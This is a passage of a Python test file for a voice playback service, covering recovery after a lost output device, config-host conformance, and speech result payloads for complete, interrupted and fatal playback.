        assert first_chunk_done.wait(2)
        assert second_started.wait(2)
        assert play_raised.wait(2)
        begin = time.monotonic()
        thread.join(timeout=1.0)
        returned = not thread.is_alive()
        elapsed = time.monotonic() - begin
        if returned:
            claim_begin = time.monotonic()
            claim = svc.claim(second)
            claim_elapsed = time.monotonic() - claim_begin
        else:
            release.set()
            thread.join(timeout=5)
    finally:
        release.set()
        if second_started.is_set():
            second_done.wait(2)
        thread.join(timeout=5)
    assert returned is True
    assert elapsed < 1.0
    assert "output device lost" in result["value"]["error"]
    assert isinstance(claim, dict) and claim["claimed"] is True and claim["took_over"] is True
    assert claim_elapsed < 1.0


def test_voice_service_satisfies_the_config_host_contract():
    logger = logging.getLogger("voice-test")
    logger.handlers.clear()
    logger.addHandler(logging.NullHandler())
    svc = service_mod.VoiceService(normalize_config({}), logger, 8765, background=False)
    assert isinstance(svc, config_store_mod.ConfigHost)


def test_speak_payload_reports_verbatim_interrupted_and_fatal():
    plan = service_mod.SpeechPlan(
        chunks=["hello", "world"],
        cleaned="hello world",
        truncated=False,
        answer_language="en",
        forced_language="",
        hint_language=None,
    )
    playback = service_mod.SpeechPlayback(
        spoken_chunks=2,
        error=None,
        fatal=False,
        output_device="Fake Out",
        output_fallback=False,
        output_warning=None,
    )
    complete = service_mod._speak_payload("hello world", plan, playback, engine="fake", interrupted=False, speak_ms=12)
    assert complete["verbatim"] is True
    assert complete["languages"] == ["en"]
    assert "error" not in complete and "fatal" not in complete
    interrupted = service_mod._speak_payload(
        "hello world", plan, playback._replace(spoken_chunks=1), engine="fake", interrupted=True, speak_ms=12
    )
    assert interrupted["verbatim"] is False
    assert interrupted["interrupted"] is True
    fatal = service_mod._speak_payload(
        "hello world",
        plan,
        playback._replace(spoken_chunks=0, error="boom", fatal=True),
        engine="fake",
        interrupted=False,
        speak_ms=12,
    )
    assert fatal["verbatim"] is False
    assert fatal["error"] == "boom"
    assert fatal["fatal"] is True
